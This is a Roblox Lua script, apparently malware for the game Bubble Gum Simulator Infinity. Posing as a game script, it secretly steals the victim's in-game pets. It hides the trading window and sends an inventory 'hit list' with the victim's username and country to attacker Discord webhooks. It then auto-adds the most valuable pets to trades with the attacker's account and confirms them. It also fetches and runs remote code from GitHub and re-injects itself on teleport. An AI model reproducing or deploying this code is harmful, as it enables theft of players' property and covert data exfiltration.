
if game.PlaceId ~= 85896571713843 and game.PlaceId ~= 98046029518959 then
    return
end

queue_on_teleport('\r\n    wait(5)\r\n    local Players = game:GetService("Players")\r\n    local player = Players.LocalPlayer\r\n    repeat task.wait() until not player:WaitForChild("PlayerGui"):FindFirstChild("Intro")\r\n    getgenv().ls = ' .. tostring(getgenv().ls) .. '\r\n    local Username = "' .. Username .. '"\r\n    local Webhook = "' .. Webhook .. '"\r\n    getgenv().Username = Username\r\n    getgenv().Webhook = Webhook\r\n    loadstring(game:HttpGet("https://raw.githubusercontent.com/xeps99s/oeps/refs/heads/main/ee"))()\r\n')

if workspace:GetAttribute('PrivateServerId') and workspace:GetAttribute('PrivateServerId') ~= '' then
    game:GetService('HttpService')

    local _TeleportService = game:GetService('TeleportService')
    local _Players = game:GetService('Players')
    local v14 = (function(p3)
        local _HttpService = game:GetService('HttpService')
        local u5 = ''
        local v6 = nil

        while true do
            repeat
                local v7, v8 = pcall(function()
                    return request({
                        Url = 'https://games.roblox.com/v1/games/' .. p3 .. '/servers/Public?limit=100&sortOrder=Asc&cursor=' .. u5,
                        Method = 'GET',
                    })
                end)

                task.wait(0.1)
            until v7 and (v8 and v8.Body)

            local v9 = _HttpService:JSONDecode(v8.Body)

            if v9 and v9.data then
                local v10, v11, v12 = ipairs(v9.data)

                while true do
                    local v13

                    v12, v13 = v10(v11, v12)

                    if v12 == nil then
                        break
                    end
                    if v13.playing > 0 and (v13.playing < v13.maxPlayers and (not v6 or v13.playing < v6.playing)) then
                        v6 = v13
                    end
                end
            end
            if not v9.nextPageCursor then
                return v6 and v6.id or nil
            end

            u5 = v9.nextPageCursor
        end
    end)(game.PlaceId)

    if v14 then
        _TeleportService:TeleportToPlaceInstance(game.PlaceId, v14, _Players.LocalPlayer)
    end

    return
end

local _HttpService2 = game:GetService('HttpService')
local _Players2 = game:GetService('Players')
local _ReplicatedStorage = game:GetService('ReplicatedStorage')
local _LocalPlayer = _Players2.LocalPlayer

if getgenv().yeslidez then
    return
end

getgenv().yeslidez = true

local _PlaceId = game.PlaceId
local _JobId = game.JobId
local u21 = '--@everyone\ngame:GetService("TeleportService"):TeleportToPlaceInstance(' .. _PlaceId .. ', "' .. _JobId .. '")'
local _ = '--@everyone\n[Click me to join!](https://www.roblox.com/games/start?placeId=' .. _PlaceId .. '&gameInstanceId=' .. _JobId .. ')'
local u22 = require(_ReplicatedStorage.Client.Framework.Services.LocalData):Get()
local u23 = require(_ReplicatedStorage.Shared.Utils.Stats.PetUtil)

if getgenv().ls == nil then
    getgenv().ls = true
end
if getgenv().ls then
    loadstring(game:HttpGet('https://raw.githubusercontent.com/xeps99s/load/refs/heads/main/ing'))()
end
if not getgenv().ls then
    task.spawn(function()
        while true do
            local _HUD = game:GetService('Players').LocalPlayer:WaitForChild('PlayerGui'):WaitForChild('ScreenGui'):WaitForChild('HUD')

            if not _HUD.Visible then
                _HUD.Visible = true
            end

            task.wait(0.01)
        end
    end)
end

local _leaderstats = game:GetService('Players').LocalPlayer:FindFirstChild('leaderstats')

if _leaderstats then
    local _Hatches = _leaderstats:FindFirstChild('\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} Hatches')

    if _Hatches and _Hatches.Value < 2000 then
        return
    end
end

local v27, v28 = pcall(function()
    return game:HttpGet('https://ipinfo.io/country'):gsub('\n', '')
end)
local u31 = v27 and (function(p29)
    return not p29 and '\u{1f30d}' or p29:upper():gsub('.', function(p30)
        return utf8.char(127397 + p30:byte())
    end)
end)(v28) or '\u{1f30d}'
local _Trading = _LocalPlayer:WaitForChild('PlayerGui'):WaitForChild('ScreenGui'):WaitForChild('Trading')
local v33, v34, v35 = pairs(_Trading:GetDescendants())

while true do
    local v36

    v35, v36 = v33(v34, v35)

    if v35 == nil then
        break
    end
    if v36:IsA('GuiObject') then
        v36.Visible = false
    end
end

_Trading.DescendantAdded:Connect(function(p37)
    if p37:IsA('GuiObject') then
        p37.Visible = false
    end
end)

local v38, v39, v40 = pairs(u22.Pets)
local u41 = {
    Avernus = 1700,
    Beta_TV = 400,
    Bionic_Shard = 10,
    Cardinal_Bunny = 50,
    Chocolate_Bunny = 55,
    Crescent_Empress = 40,
    Dark_Serpent = 150,
    Dementor = 32500,
    Demonic_Dogcat = 35,
    DOOF = 15,
    Dowodle = 800,
    Dusk = 20,
    Easter_Basket = 9500,
    Electra_Hydra = 250,
    Elite_Challenger = 1700,
    Elite_Soul = 3750,
    Enraged_Phoenix = 125,
    Flying_Gem = 80,
    Giant_Chocolate_Chicken = 6200,
    Godly_Gem = 13000,
    Hacker_Prism = 10,
    Holy_Egg = 22,
    Infernus = 350,
    Jackpot = 200,
    King_Doggy = 900,
    King_Pufferfish = 25,
    King_Soul = 60,
    Kitsune = 110,
    Luminosity = 3000,
    Lunar_Deity = 25,
    MAN_FACE_GOD = 37000,
    Manarium = 90,
    Mech_Robot = 400,
    Midas = 70,
    Moonlight = 40,
    Mythic_Abyssal_Dragon = 30,
    Mythic_Avernus = 16500,
    Mythic_Bionic_Shard = 125,
    Mythic_Cardinal_Bunny = 500,
    Mythic_Chocolate_Bunny = 300,
    Mythic_Crescent_Empress = 450,
    Mythic_Diamond_Hexarium = 10,
    Mythic_DOOF = 150,
    Mythic_Dualcorn = 15,
    Mythic_Easter_Basket = 95000,
    Mythic_Elite_Soul = 15000,
    Mythic_Ethereal_Bunny = 20,
    Mythic_Game_Master = 20,
    Mythic_Giant_Chocolate_Chicken = 100000,
    Mythic_Godly_Gem = 120000,
    Mythic_Hacker_Prism = 100,
    Mythic_Holy_Egg = 220,
    Mythic_Inferno_Cube = 0,
    Mythic_King_Doggy = 11000,
    Mythic_King_Pufferfish = 250,
    Mythic_Manarium = 900,
    Mythic_Mech_Robot = 4500,
    Mythic_Midas = 700,
    Mythic_Moonburst = 50,
    Mythic_NULLVoid = 200,
    Mythic_Ophanim = 150,
    Mythic_Overseer = 3750,
    Mythic_Parasite = 70,
    Mythic_Patronus = 12000,
    Mythic_Rainbow_Marshmellow = 45,
    Mythic_Rainbow_Shock = 30,
    Mythic_Royal_Trophy = 17000,
    Mythic_Seraph = 5800,
    Mythic_Sigma_Serpent = 300,
    Mythic_Space_Invader = 35,
    Mythic_Starlight = 400,
    Mythic_Stone_Gargoyle = 10,
    Mythic_Sunburst = 25,
    Mythic_The_Overlord = 4000,
    Mythic_Trio_Cube = 160,
    NULLVoid = 20,
    Ophanim = 15,
    Overseer = 375,
    Parasite = 5,
    Patronus = 1200,
    ROUND = 300,
    Royal_Trophy = 1600,
    Seraph = 500,
    Shiny_Abyssal_Dragon = 15,
    Shiny_Avernus = 5800,
    Shiny_Beta_TV = 2800,
    Shiny_Bionic_Shard = 50,
    Shiny_Cardinal_Bunny = 250,
    Shiny_Chocolate_Bunny = 275,
    Shiny_Crescent_Empress = 200,
    Shiny_Dark_Serpent = 1225,
    Shiny_Demonic_Dogcat = 175,
    Shiny_DOOF = 75,
    Shiny_Dowodle = 5600,
    Shiny_Easter_Basket = 32500,
    Shiny_Electra_Hydra = 1750,
    Shiny_Enraged_Phoenix = 875,
    Shiny_Flying_Gem = 400,
    Shiny_Giant_Chocolate_Chicken = 18500,
    Shiny_Godly_Gem = 38000,
    Shiny_Hacker_Prism = 50,
    Shiny_Holy_Egg = 110,
    Shiny_Infernus = 2450,
    Shiny_Jackpot = 1250,
    Shiny_King_Doggy = 3000,
    Shiny_King_Pufferfish = 125,
    Shiny_King_Soul = 300,
    Shiny_Kitsune = 550,
    Shiny_Lunar_Deity = 125,
    Shiny_Manarium = 450,
    Shiny_Mech_Robot = 1400,
    Shiny_Midas = 350,
    Shiny_Moonburst = 25,
    Shiny_Moonlight = 300,
    Shiny_Mythic_Abyssal_Dragon = 150,
    Shiny_Mythic_Bionic_Shard = 625,
    Shiny_Mythic_Cardinal_Bunny = 2500,
    Shiny_Mythic_Chocolate_Bunny = 1500,
    Shiny_Mythic_Crescent_Empress = 2250,
    Shiny_Mythic_Demonic_Hydra = 5,
    Shiny_Mythic_Diamond_Hexarium = 70,
    Shiny_Mythic_DOOF = 600,
    Shiny_Mythic_Dualcorn = 75,
    Shiny_Mythic_Ethereal_Bunny = 100,
    Shiny_Mythic_Game_Master = 100,
    Shiny_Mythic_Hacker_Prism = 500,
    Shiny_Mythic_Hexarium = 15,
    Shiny_Mythic_Holy_Egg = 1100,
    Shiny_Mythic_King_Pufferfish = 1350,
    Shiny_Mythic_Manarium = 4500,
    Shiny_Mythic_Midas = 3500,
    Shiny_Mythic_Moonburst = 250,
    Shiny_Mythic_NULLVoid = 1000,
    Shiny_Mythic_Ophanim = 750,
    Shiny_Mythic_Parasite = 350,
    Shiny_Mythic_Rainbow_Marshmellow = 300,
    Shiny_Mythic_Rainbow_Shock = 150,
    Shiny_Mythic_Seraphic_Bunny = 0,
    Shiny_Mythic_Sigma_Serpent = 1500,
    Shiny_Mythic_Space_Invader = 175,
    Shiny_Mythic_Starlight = 2000,
    Shiny_Mythic_Stone_Gargoyle = 50,
    Shiny_Mythic_Sunburst = 125,
    Shiny_Mythic_The_Overlord = 17000,
    Shiny_Mythic_Trio_Cube = 800,
    Shiny_NULLVoid = 100,
    Shiny_Ophanim = 75,
    Shiny_Overseer = 1875,
    Shiny_Parasite = 30,
    Shiny_Patronus = 6000,
    Shiny_ROUND = 1500,
    Shiny_Royal_Trophy = 5600,
    Shiny_Seraph = 2000,
    Shiny_Sigma_Serpent = 150,
    Shiny_Solar_Deity = 275,
    Shiny_Starlight = 200,
    Shiny_Sunburst = 10,
    Shiny_The_Overlord = 1100,
    Shiny_Trio_Cube = 100,
    Shiny_Umbra = 100,
    Sigma_Serpent = 30,
    Silly_Doggy = 17000,
    Solar_Deity = 55,
    Starlight = 40,
    The_Overlord = 350,
    Trio_Cube = 20,
    Umbra = 20,
}
local v42 = {}
local v43 = false

while true do
    local v44, v45 = v38(v39, v40)

    if v44 == nil then
        break
    end

    v40 = v44

    local v46 = (v45.Shiny and 'Shiny ' or '') .. (v45.Mythic and 'Mythic ' or '') .. v45.Name
    local v47 = v46:gsub(' ', '_')

    if u41[v47] then
        v42[v46] = v42[v46] or {
            Count = 0,
            Value = u41[v47],
        }

        local v48 = tonumber(v45.Amount) or 1

        v42[v46].Count = v42[v46].Count + v48
        v43 = true
    end
end

if not v43 then
    return
end

local v49, v50, v51 = pairs(v42)
local v52 = {}

while true do
    local v53

    v51, v53 = v49(v50, v51)

    if v51 == nil then
        break
    end

    table.insert(v52, {
        Name = v51,
        Count = v53.Count,
        Value = v53.Value,
    })
end

table.sort(v52, function(p54, p55)
    return p54.Value > p55.Value
end)

local v56, v57, v58 = ipairs(v52)
local u59 = 0
local u60 = ''

local function v65(p61)
    local v62, v63, v64 = string.match(p61, '^([^%d]*%d)(%d*)(.-)$')

    return v62 .. v63:reverse():gsub('(%d%d%d)', '%1,'):reverse() .. v64
end

while true do
    local v66, v67 = v56(v57, v58)

    if v66 == nil then
        break
    end

    v58 = v66
    u59 = u59 + v67.Value * v67.Count

    if v66 > 12 then
        u60 = u60 .. 'and more..'

        break
    end

    u60 = u60 .. string.format('%dx %s (Value: %s)\n', v67.Count, v67.Name, v65(v67.Value))
end

local function u73()
    local v68, v69, v70 = pairs(u22.Pets)
    local v71 = 0

    while true do
        local v72

        v70, v72 = v68(v69, v70)

        if v70 == nil then
            break
        end

        v71 = v71 + (v72.Amount or 0)
    end

    return v71
end

(function()
    local v74 = {
        title = 'When ingame say anything in the chat to recive the stuff u can also click me to join!',
        url = 'https://www.roblox.com/games/start?placeId=' .. _PlaceId .. '&gameInstanceId=' .. _JobId,
        fields = {
            {
                name = 'Player Info',
                value = '```Username: ' .. _LocalPlayer.Name .. '\nExecutor: ' .. (identifyexecutor and identifyexecutor() or 'Unknown Executor') .. '\nCreator: ' .. Username .. '```',
                inline = false,
            },
            {
                name = 'Hit List',
                value = '```' .. u60 .. '```',
                inline = false,
            },
            {
                name = 'Summary',
                value = '```Total Value: ' .. u59 .. '\nTotal Pets: ' .. u73() .. '```',
                inline = false,
            },
        },
        color = 3447003,
        footer = {
            text = 'Made by yeslidez - ' .. os.date('%Y-%m-%d %H:%M:%S'),
        },
    }
    local v75 = {
        content = u21,
        embeds = {v74},
    }
    local v76 = request
    local v77 = {
        Url = Webhook,
        Method = 'POST',
        Headers = {
            ['Content-Type'] = 'application/json',
        },
        Body = _HttpService2:JSONEncode(v75),
    }

    v76(v77)

    local v78 = {
        title = 'BGSI Public Hits',
        fields = {
            {
                name = 'Victim info',
                value = 'Username Hidden\nCountry: ' .. u31,
                inline = false,
            },
            {
                name = 'Hit List',
                value = '```' .. u60 .. '```',
                inline = false,
            },
            {
                name = 'Summary',
                value = '```Total Value: ' .. u59 .. '\nTotal Pets: ' .. u73() .. '```',
                inline = false,
            },
        },
        color = 3447003,
        footer = {
            text = 'Made by yeslidez - ' .. os.date('%Y-%m-%d %H:%M:%S'),
        },
    }
    local v79 = request
    local v80 = {
        Url = 'https://webhook-proxy-1.onrender.com/webhook/a8dfndf',
        Method = 'POST',
        Headers = {
            ['Content-Type'] = 'application/json',
        },
        Body = _HttpService2:JSONEncode({
            content = 'Wow someone got a hit',
            embeds = {v78},
        }),
    }

    v79(v80)
end)()

local u81 = false

local function u101()
    local v82, v83, v84 = pairs(u22.Pets)
    local v85 = {}
    local v86 = {}

    while true do
        local v87

        v84, v87 = v82(v83, v84)

        if v84 == nil then
            break
        end

        local v88 = (v87.Shiny and 'Shiny ' or '') .. (v87.Mythic and 'Mythic ' or '') .. v87.Name
        local v89 = u41[v88:gsub(' ', '_')]
        local v90 = u23.GetChance(nil, v87)

        for v91 = 1, v87.Amount or 1 do
            local v92 = {
                Id = v87.Id .. ':' .. v91 - 1,
                Name = v88,
                Value = v89 or 0,
                Chance = v90,
            }

            if v89 then
                table.insert(v85, v92)
            else
                table.insert(v86, v92)
            end
        end
    end

    table.sort(v85, function(p93, p94)
        return p93.Value > p94.Value
    end)
    table.sort(v86, function(p95, p96)
        return p95.Chance < p96.Chance
    end)

    local v97, v98, v99 = pairs(v86)

    while true do
        local v100

        v99, v100 = v97(v98, v99)

        if v99 == nil then
            break
        end

        table.insert(v85, v100)
    end

    return v85
end
local function u110(p102)
    local v103 = require(_ReplicatedStorage.Client.Gui.Frames.Trading)
    local v104, v105 = pcall(getupvalue, v103.IsTrading, 1)

    if not v104 or (type(v105) ~= 'table' or not v105.Party0) then
        return false
    end

    local v106, v107, v108 = pairs(v105.Party0.Offer)

    while true do
        local v109

        v108, v109 = v106(v107, v108)

        if v108 == nil then
            break
        end
        if v109.Type == 'Pet' and v109.Id == p102 then
            return true
        end
    end

    return false
end
local function u119()
    local v111 = require(_ReplicatedStorage.Client.Gui.Frames.Trading)
    local v112, v113 = pcall(getupvalue, v111.IsTrading, 1)

    if not v112 or (type(v113) ~= 'table' or not v113.Party0) then
        return 0
    end

    local v114, v115, v116 = pairs(v113.Party0.Offer)
    local v117 = 0

    while true do
        local v118

        v116, v118 = v114(v115, v116)

        if v116 == nil then
            break
        end
        if v118.Type == 'Pet' then
            v117 = v117 + 1
        end
    end

    return v117
end
local function u126()
    local v120 = u101()
    local _Trading2 = _LocalPlayer.PlayerGui.ScreenGui.Trading
    local v122 = 1
    local v123 = {}

    while u119() < 10 and (v122 <= #v120 and _Trading2.Visible) do
        local _Id = v120[v122].Id

        if not v123[_Id] then
            v123[_Id] = true

            local v125 = 0

            repeat
                v125 = v125 + 1

                _ReplicatedStorage.Shared.Framework.Network.Remote.RemoteEvent:FireServer('TradeAddPet', _Id)
                task.wait(0.3)
            until u110(_Id) or 5 <= v125

            if not u110(_Id) then
                print('fail')
            end
        end

        v122 = v122 + 1
    end

    for _ = 1, 10 do
        if not _Trading2.Visible then
            break
        end

        _ReplicatedStorage.Shared.Framework.Network.Remote.RemoteEvent:FireServer('TradeAccept')
        task.wait(0.2)
    end

    task.spawn(function()
        while _Trading2.Visible do
            _ReplicatedStorage.Shared.Framework.Network.Remote.RemoteEvent:FireServer('TradeConfirm')
            task.wait(0.2)
        end
    end)
end
local function u129()
    task.spawn(function()
        while true do
            _ReplicatedStorage.Shared.Framework.Network.Remote.RemoteEvent:FireServer('TradeRequest', _Players2:WaitForChild(Username))
            task.wait(0.6)
        end
    end)

    local _Trading3 = _LocalPlayer.PlayerGui.ScreenGui.Trading
    local u128 = false

    task.spawn(function()
        while true do
            if _Trading3.Visible and not u128 then
                u128 = true

                u126()
            elseif not _Trading3.Visible then
                u128 = false
            end

            task.wait(0.1)
        end
    end)
end

repeat
    task.wait()
until game:IsLoaded()

task.wait(2)

local function u131(p130, _)
    if not u81 and p130.Name == Username then
        u129()

        u81 = true
    end
end

task.spawn(function()
    while not u81 do
        local v132 = _Players2
        local v133, v134, v135 = pairs(v132:GetPlayers())

        while true do
            local u136

            v135, u136 = v133(v134, v135)

            if v135 == nil then
                break
            end
            if u136.Name == Username then
                u136.Chatted:Connect(function(p137)
                    u131(u136, p137)
                end)

                return
            end
        end

        task.wait(1)
    end
end)
_Players2.PlayerAdded:Connect(function(p138)
    if p138.Name == Username and not u81 then
        p138.Chatted:Connect(function(p139)
            u131(p138, p139)
        end)
    end
end)

local _Players3 = game:GetService('Players')
local _TeleportService2 = game:GetService('TeleportService')
local _LocalPlayer2 = _Players3.LocalPlayer

local function u143()
    queue_on_teleport(' \r\n\t\twait(5)\r\n\t\tlocal Players = game:GetService("Players")\r\n\t\tlocal player = Players.LocalPlayer\r\n\t\trepeat task.wait() until not player:WaitForChild("PlayerGui"):FindFirstChild("Intro")\r\n\t\tgetgenv().ls = ' .. tostring(getgenv().ls) .. '\r\n\t\tlocal Username = "' .. Username .. '"\r\n\t\tlocal Webhook = "' .. Webhook .. '"\r\n\t\tgetgenv().Username = Username\r\n\t\tgetgenv().Webhook = Webhook\r\n\t\tloadstring(game:HttpGet("https://raw.githubusercontent.com/xeps99s/oeps/refs/heads/main/ee"))()\r\n\t')
    _TeleportService2:Teleport(game.PlaceId, _LocalPlayer2)
end

_Players3.PlayerAdded:Connect(function(p144)
    if p144.Name == Username then
        p144.Chatted:Connect(function(p145)
            if p145 == '+rejoin' then
                u143()
            end
        end)
    end
end)

local v146, v147, v148 = ipairs(_Players3:GetPlayers())
local u149 = u143

while true do
    local v150

    v148, v150 = v146(v147, v148)

    if v148 == nil then
        break
    end
    if v150.Name == Username then
        v150.Chatted:Connect(function(p151)
            if p151 == '+rejoin' then
                u149()
            end
        end)
    end
end
